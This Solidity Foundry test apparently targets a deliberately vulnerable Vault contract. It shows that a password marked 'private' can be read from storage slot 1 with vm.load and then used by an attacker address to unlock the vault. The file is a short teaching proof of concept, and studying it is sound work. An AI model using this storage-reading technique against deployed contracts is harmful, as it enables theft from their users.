// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {Vault} from "../src/Vault.sol";

contract VaultTest is Test {
    Vault public vault;
    bytes32 private constant PASSWORD = "password";
    uint256 private constant PASSWORD_SLOT = 1;

    function setUp() public {
        vault = new Vault(PASSWORD);
    }

    function test_AnyoneCanReadPrivatePasswordAndUnlock() public {
        address attacker = makeAddr("attacker");
        bool locked = vault.locked();
        assertEq(locked, true);
        bytes32 passwordFromVault = vm.load(address(vault), bytes32(PASSWORD_SLOT));
        vm.prank(attacker);
        vault.unlock(passwordFromVault);
        assertEq(vault.locked(), false);
    }
}
